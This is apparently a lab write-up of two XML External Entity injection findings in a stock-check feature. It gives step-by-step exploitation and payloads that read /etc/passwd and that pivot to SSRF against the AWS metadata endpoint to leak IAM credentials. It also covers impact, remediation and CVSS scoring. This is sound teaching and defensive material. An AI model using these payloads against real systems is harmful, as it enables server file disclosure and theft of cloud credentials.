# XXE

## 5. XML External Entity (XXE) Injection to Retrieve Local Files

### **Description**

The application features a stock check mechanism that accepts and parses XML input from the client. However, the backend XML parser is insecurely configured and supports the resolution of external Document Type Definitions (DTDs) and custom entities.

Because the parser does not restrict external entity resolution, an attacker can define a custom XML entity that points to a local file on the server's file system using the `file://` URI scheme. When the application evaluates the XML input and reflects the parsed value back in the HTTP response (e.g., in an error message), it inadvertently discloses the contents of the targeted system file.

### **Steps to Exploit**

1. Navigate to a product page and click the "Check stock" button.
1. Intercept the resulting `POST /product/stock` request using Burp Suite and send it to the **Repeater** tab.
1. Observe that the request body contains XML data (e.g., `<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>`).
1. Inject a new `DOCTYPE` declaration immediately following the XML declaration (and before the `<stockCheck>` element) to define an external entity named `xxe` that reads the `/etc/passwd` file: `<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>`
1. Replace the integer value inside the `<productId>` tags with a reference to your newly created entity: `&xxe;`.
1. Send the modified request.
1. Observe the HTTP response. The application attempts to parse the product ID, resolves the entity, and returns an "Invalid product ID:" error that reflects the entire contents of the `/etc/passwd` file.
### **Proof of Concept**

**Original Request Body:**

XML

<?xml version="1.0" encoding="UTF-8"?>

<stockCheck>

<productId>1</productId>

<storeId>1</storeId>

</stockCheck>

**Modified Request Body (Exploit Payload):**

XML

<?xml version="1.0" encoding="UTF-8"?>

<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>

<stockCheck>

<productId>&xxe;</productId>

<storeId>1</storeId>

</stockCheck>

![Screenshot](media/image38.png)

![Screenshot](media/image19.png)

### **Impact**

- Disclosure of highly sensitive local system files (e.g., `/etc/passwd`, configuration files, SSH keys).
- Potential disclosure of application source code.
- In some environments, XXE can be leveraged to pivot into Server-Side Request Forgery (SSRF) attacks against the internal network.
### **Mitigation / Remediation**

1. **Disable DTDs:** The most effective defense against XXE is to completely disable the processing of external Document Type Definitions (DTDs) and external entities in the XML parser configuration. For example, in Java, this involves setting features like `http://apache.org/xml/features/disallow-doctype-decl` to `true`.
1. **Use Safer Data Formats:** If the application does not strictly require the complexities of XML, migrate the data exchange format to JSON, which does not suffer from entity expansion vulnerabilities.
1. **Input Validation:** Implement strict allowlisting on all user input before it is passed to the XML parser.
### **CVSS Score**

**CVSS v3.1 Score:** 7.5 (High) **Vector:**[ ](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)[CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)

### **CVSS Justification**

- **Attack Vector:** Network (Exploitable remotely via standard HTTP requests).
- **Attack Complexity:** Low (Payload utilizes standard XML syntax).
- **Privileges Required:** None (The stock check feature is unauthenticated).
- **User Interaction:** None (Executes directly via server-side manipulation).
- **Scope:** Unchanged (Impact is contained to the vulnerable application and its host).
- **Confidentiality Impact:** High (Attacker gains access to sensitive system files).
- **Integrity Impact:** None (The attacker is only reading files, not modifying them).
- **Availability Impact:** None (The attack does not disrupt the application server).
## 6. Exploiting XXE to perform SSRF attacks

### **Description**

The application features a stock check mechanism that processes XML input but is insecurely configured to resolve external Document Type Definitions (DTDs) and custom entities.

While XXE is commonly used to read local files, this vulnerability can be escalated into a Server-Side Request Forgery (SSRF) attack. By defining an external entity that uses the `http://` URI scheme instead of `file://`, an attacker can force the backend server to issue HTTP requests to arbitrary internal or external systems. In a cloud environment (like AWS EC2), this allows the attacker to target the non-routable metadata service at `http://169.254.169.254/` to recursively enumerate directories and steal highly sensitive cloud infrastructure credentials, such as Identity and Access Management (IAM) keys.

### **Steps to Exploit**

1. Navigate to any product page and click the "Check stock" button.
1. Intercept the resulting `POST /product/stock` request using Burp Suite and send it to the **Repeater** tab.
1. Inject a new `DOCTYPE` declaration immediately following the XML declaration to define an external entity named `xxe` that targets the cloud metadata IP: `<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>`
1. Replace the integer value inside the `<productId>` tags with the entity reference: `&xxe;`.
1. Send the modified request. The application will return an "Invalid product ID:" error that reflects the directory listing of the metadata endpoint (e.g., `latest`).
1. Iteratively update the URL in your entity definition to traverse the metadata directory structure based on the server's responses:
  1. `http://169.254.169.254/latest/meta-data/iam/security-credentials/admin`
1. Send the final payload targeting the `admin` endpoint. The response will leak the AWS IAM JSON object containing the `AccessKeyId`, `SecretAccessKey`, and `Token`, solving the lab.
### **Proof of Concept**

**Original Request Body:**

XML

<?xml version="1.0" encoding="UTF-8"?>

<stockCheck>

<productId>1</productId>

<storeId>1</storeId>

</stockCheck>

**Modified Request Body (Final Exploit Payload):**

XML

<?xml version="1.0" encoding="UTF-8"?>

<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin"> ]>

<stockCheck>

<productId>&xxe;</productId>

<storeId>1</storeId>

</stockCheck>

![Screenshot](media/image40.png)

![Screenshot](media/image45.png)

### **Impact**

- **Cloud Infrastructure Compromise:** Stolen IAM keys can allow an attacker to pivot from the web application into the underlying AWS environment.
- **Full SSRF Capabilities:** The attacker can interact with any internal network services that the vulnerable web server can reach (e.g., internal databases, administrative panels, other microservices).
- **Information Disclosure:** Complete visibility into cloud configuration and internal network topology.
### **Mitigation / Remediation**

1. **Disable DTDs (Application Level):** Completely disable the processing of external Document Type Definitions (DTDs) and external entities in the XML parser configuration. This is the primary defense against all forms of XXE.
1. **Require IMDSv2 (Infrastructure Level):** If hosting on AWS, configure the EC2 instance to strictly require Instance Metadata Service Version 2 (IMDSv2). IMDSv2 requires a specific session token header (`X-aws-ec2-metadata-token`) to be present in the request, which prevents simple `GET` request SSRF attacks from succeeding.
1. **Network Segmentation:** Implement strict egress filtering. The web application container/server should not be permitted to make outbound HTTP requests to the `169.254.169.254` address unless explicitly required and heavily restricted.
### **CVSS Score**

**CVSS v3.1 Score:** 10.0 (Critical) **Vector:**[ ](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H)[CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H](https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H)

### **CVSS Justification**

- **Attack Vector:** Network (Exploitable remotely via standard HTTP requests).
- **Attack Complexity:** Low (Payload utilizes standard XML syntax and predictable cloud endpoints).
- **Privileges Required:** None (The stock check feature is unauthenticated).
- **User Interaction:** None (Executes directly via server-side manipulation).
- **Scope:** Changed (The attacker successfully pivots from the vulnerable web application to the underlying cloud hosting infrastructure).
- **Confidentiality Impact:** High (Attacker gains access to critical cloud IAM credentials).
- **Integrity Impact:** High (Stolen IAM keys can be used to modify cloud infrastructure).
- **Availability Impact:** High (Stolen IAM keys can be used to destroy or shut down cloud instances).
